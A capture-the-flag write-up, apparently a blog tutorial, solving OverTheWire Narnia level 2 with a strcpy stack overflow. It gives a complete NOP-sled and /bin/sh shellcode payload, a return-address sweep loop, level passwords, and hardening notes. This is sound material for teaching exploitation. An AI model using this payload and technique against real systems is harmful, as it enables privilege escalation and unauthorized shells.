---
title: "OverTheWire Narnia — Level 2 → 3"
description: "A step by step tutorial for OverTheWire Narnia Level 2 → 3."
pubDate: "2024-06-07"
slug: "overTheWire-Narnia-Level-2-to-3"
category: "Pwn"
series: "narnia"
seriesOrder: 3
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "shellcode", "gdb", "ssh", "mitigations"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia3.html"
comments: true
readingTime: 7
---

## Login

Log in with the password from Level 1 → 2 (my run gave `5agRAXeBdG`).

```bash
ssh narnia2@narnia.labs.overthewire.org -p 2226
# password: 5agRAXeBdG
```

> **Why?** Each Narnia stage is a separate UNIX user. To solve Level 1 → 2 you must become `narnia2`.

---

## Task

Binary to exploit: **`/narnia/narnia2`**

The program copies **`argv[1]`** into a **128-byte local buffer with `strcpy`** with no bounds checks. Because `/narnia/narnia2` is a `setuid` binary owned by `narnia3`, writing past the end of `buf` corrupts adjacent stack frame metadata—specifically the **saved base pointer (`EBP`)** and the **saved return address (`RET`)**—allowing us to hijack `main`'s return into shellcode and spawn a `narnia3` shell.

> **Why?** On 32-bit, the stack frame holds `[buf(128)] [saved EBP (4)] [saved RET (4)]`. If we write ≥132 bytes, `RET` becomes ours.

---

## A little bit of Theory

On 32-bit Linux x86 (`cdecl`), the stack grows **downward** (from high virtual addresses toward low virtual addresses), whereas `strcpy` copies bytes **upward** (from lower addresses to higher addresses). When `main` sets up its stack frame, the 128-byte array `buf` sits at the bottom of the frame, directly below the caller's saved `EBP` and saved `RET`:

```text
Low addresses                                       High addresses
+---------------------+---------------+---------------+------------+
| buf[0 .. 127]       | saved EBP (4) | saved RET (4) | argv / env |
+---------------------+---------------+---------------+------------+
  ------ strcpy() writes left to right (low -> high) ------------->
```

* **Offset to RET:** `128 + 4 = 132` bytes.
* **Payload layout (argv, not stdin):**
  `104×NOP` + **23-byte `/bin/sh` shellcode** + `5×NOP` = **132 bytes**, then **RET** pointing **back into the NOP block**.
* **Stability & stack layout (`setarch i386 -R env -i`):** Two mechanisms shift stack addresses between executions. First, kernel **ASLR** randomizes the stack base on every `execve` (GDB disables randomization by default, whereas a normal shell run does not). Second, the kernel places `argv` strings, `environ` strings, and the ELF auxiliary vector near the top of the user stack before `main` starts—so any difference in environment variables or even `argv[0]` path length (`./narnia2` vs `/narnia/narnia2`) shifts `buf`'s virtual address. Running both calibration and the final exploit under `setarch i386 -R` (sets `ADDR_NO_RANDOMIZE` via `personality(2)`) and `env -i` (clears `environ`) locks the stack layout across GDB and direct runs.
* **How the 23-byte shellcode works:** Under the 32-bit Linux `int 0x80` syscall ABI, `execve(filename, argv, envp)` expects syscall number `11` (`0x0b`) in `EAX`, the pathname pointer in `EBX`, `argv` (`0`) in `ECX`, and `envp` (`0`) in `EDX`. The stub zeroes `EAX` (`xor eax, eax`), pushes a NUL word (`push eax`), pushes `"//sh"` and `"/bin"` (using `//` to pad to 4 bytes without introducing `\x00`; Linux collapses `//` to `/`), points `EBX` at `ESP`, sets `ECX = EDX = 0`, loads `AL = 0x0b`, and triggers `int 0x80`. Zero `\x00` bytes appear in the stub so `strcpy` copies all 23 bytes intact.
* **UTF-8 pitfall:** In Python 3, `print("\x90")` emits **UTF-8** (`0xC2 0x90`). Always write **raw bytes** with `sys.stdout.buffer.write(...)`.
* **`RET` must avoid `\x00`:** Command substitution `$(...)` strips NUL bytes (`ignored null byte in input`), and `strcpy` stops copying at the first `\x00`. If the little-endian `RET` contains `0x00` (e.g., `0xffffdd00` → `\x00\xdd\xff\xff`), the address gets truncated before reaching the saved return slot.

### Companion inspection before GDB

Before opening GDB, you can check the binary's mitigations and stack frame statically using `readelf` and `objdump` (or `checksec --file=/narnia/narnia2`):

* `readelf -l /narnia/narnia2 | grep GNU_STACK` — confirms `RWE` flags on the stack segment, meaning stack pages are executable so jumping into `buf` won't immediately trigger `SIGSEGV`.
* `objdump -d -M intel /narnia/narnia2` — shows `main`'s `sub esp, ...` frame allocation and confirms there are no `__stack_chk_fail` canary checks around `strcpy`.

**Further reading**

* Aleph One — *Smashing The Stack For Fun And Profit*
* `man strcpy`, `man setarch`, `man personality`, `man readelf`
* Exploit-DB Linux stack overflow & shellcode primers

---

## Solution

### 1) Verify the RET overwrite offset (132)

```bash
cd /narnia
gdb -q /narnia/narnia2 <<'GDB'
run $(python3 -c 'print("A"*132 + "BBBB")')
quit
GDB
```

> **Why?** Seeing `EIP=0x42424242` (BBBB) confirms the exact offset to RET is 132.

---

### 2) Calibrate on the **exact layout** (ASLR-off + empty env)

Start GDB with the wrapper so the stack matches the real run:

```bash
setarch i386 -R env -i gdb -q /narnia/narnia2
```

Run with the **exact** 132-byte pre-RET layout (single line):

```
run $(python3 -c 'import sys;S=b"\x90"*104;H=b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80";P=b"\x90"*5;sys.stdout.buffer.write(S+H+P+b"BBBB")')
```

Dump the stack where your buffer sits:

```
x/200bx $esp-240
```

> **Why?** You’ll **see** a big `0x90` block (NOP sled) followed by the shellcode bytes. **Pick a RET inside that NOP block** (or the first byte of the shellcode). Be sure the chosen address has **no `\x00` when packed little-endian**.

---

### 3) Pop the shell (same wrapper, argv — not stdin)

```bash
setarch i386 -R env -i /narnia/narnia2 "$(python3 - <<'PY'
import sys,struct
SLED  = b"\x90"*104
SHELL = (b"\x31\xc0\x50\x68\x2f\x2f\x73\x68"
         b"\x68\x2f\x62\x69\x6e"
         b"\x89\xe3\x89\xc1\x89\xc2"
         b"\xb0\x0b\xcd\x80")
PAD   = b"\x90"*5                    # 104 + 23 + 5 = 132
RET   = 0xFFFFDD0C                   # ← replace with YOUR address (avoid ...00)
sys.stdout.buffer.write(SLED + SHELL + PAD + struct.pack('<I', RET))
PY
)"
```

> **Why?** Same layout + same process wrapper (`setarch i386 -R env -i` and the same `/narnia/narnia2` path) ⇒ the `RET` you picked lands inside your NOP sled and slides directly into `execve("/bin/sh")`. Note also why `narnia3` privileges only appear *outside* GDB: the Linux kernel drops `setuid` elevation whenever an unprivileged user attaches via `ptrace`, so GDB is strictly for calibrating the address while the direct execution keeps `euid = narnia3`.

Grab the next password:

```bash
whoami
# narnia3
cat /etc/narnia_pass/narnia3
```

---

## Password

> This is the password from **my** successful run; yours may differ based on the host snapshot. Replace this with your actual output.

```
vaeqeuzee
```

---

## Troubleshooting

* **`Illegal instruction` or just `Segmentation fault`**
  You likely jumped outside the sled. Re-do Step 2 and pick a RET clearly **inside** the `0x90` region you see in GDB under the wrapper.
  Also make sure every generator uses:

  ```python
  sys.stdout.buffer.write(b"...")
  ```

  (never `print("\x90"... )`)

* **Bash warns `ignored null byte in input`**
  Your RET contains `\x00` in little-endian (e.g., `…dd00` → `00 dd ff ff`). Choose an address ending in `…04, …08, …0c, …10, …14`, etc.

* **Still not landing? Sweep a tiny range** (same wrapper):

  ```bash
  for a in 0xffffdcf4 0xffffdcf8 0xffffdcfc 0xffffdd04 0xffffdd08 0xffffdd0c 0xffffdd10 0xffffdd14; do
    echo "[*] RET=$a"
    setarch i386 -R env -i /narnia/narnia2 "$(python3 - "$a" <<'PY'
  import sys,struct
  ret=int(sys.argv[1],16)
  SLED  = b"\x90"*104
  SHELL = (b"\x31\xc0\x50\x68\x2f\x2f\x73\x68"
           b"\x68\x2f\x62\x69\x6e"
           b"\x89\xe3\x89\xc1\x89\xc2"
           b"\xb0\x0b\xcd\x80")
  PAD   = b"\x90"*5
  sys.stdout.buffer.write(SLED + SHELL + PAD + struct.pack('<I', ret))
  PY
    )" && break
  done
  ```

* **Running from `~` says `./narnia2: No such file or directory`**
  Always `cd /narnia` and use `/narnia/narnia2`. Keeping the exact same `/narnia/narnia2` path in both GDB and the shell run also ensures `argv[0]` has identical string length so `buf` stays at the same stack address.

---

## Hardening note: how modern Linux blocks stack smashing

Classic `strcpy`-to-shellcode exploits fail on modern Linux builds because compilers and kernels layer four independent defenses over this bug class:

* **Bounded string copies:** Replacing `strcpy` with `snprintf`, `strlcpy`, or an explicit length check against `sizeof(buf)` stops the out-of-bounds write at the source level.
* **Stack canaries (`-fstack-protector-strong`):** The compiler places a per-process random guard word between local arrays and saved `EBP`/`RET`, verified via `__stack_chk_fail` before `ret` executes.
* **Non-executable stack (`NX` / `W^X`):** Marking `PT_GNU_STACK` as `RW` rather than `RWE` prevents the CPU from fetching instructions from stack pages, raising `SIGSEGV` if `EIP` jumps into `buf`.
* **ASLR + PIE + `FORTIFY_SOURCE`:** Randomizing stack and code bases defeats hardcoded `RET` addresses, while `-D_FORTIFY_SOURCE=2` (or `3`) compiles `strcpy` into `__strcpy_chk` when `sizeof(buf)` is statically known, aborting before `main` can return.

---

## Copy-paste quick run

```bash
# 1) Confirm RET offset = 132
gdb -q /narnia/narnia2 <<'GDB'
run $(python3 -c 'print("A"*132 + "BBBB")')
quit
GDB

# 2) Find a RET inside the sled (ASLR off + empty env)
setarch i386 -R env -i gdb -q /narnia/narnia2
# In GDB (single line):
# run $(python3 -c 'import sys;S=b"\x90"*104;H=b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80";P=b"\x90"*5;sys.stdout.buffer.write(S+H+P+b"BBBB")')
# then: x/200bx $esp-240  → pick an address inside the NOP block (avoid ...00)

# 3) Exploit with the same wrapper
setarch i386 -R env -i /narnia/narnia2 "$(python3 - <<'PY'
import sys,struct
SLED  = b"\x90"*104
SHELL = (b"\x31\xc0\x50\x68\x2f\x2f\x73\x68"
         b"\x68\x2f\x62\x69\x6e"
         b"\x89\xe3\x89\xc1\x89\xc2"
         b"\xb0\x0b\xcd\x80")
PAD   = b"\x90"*5
RET   = 0xFFFFDD0C  # replace with your chosen address
sys.stdout.buffer.write(SLED + SHELL + PAD + struct.pack('<I', RET))
PY
)"
whoami
cat /etc/narnia_pass/narnia3
```

---

**Congrats 🎉** You just executed a classic **stack buffer overflow** with a stable process layout and a calibrated RET. On to **Level 3 → 4**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

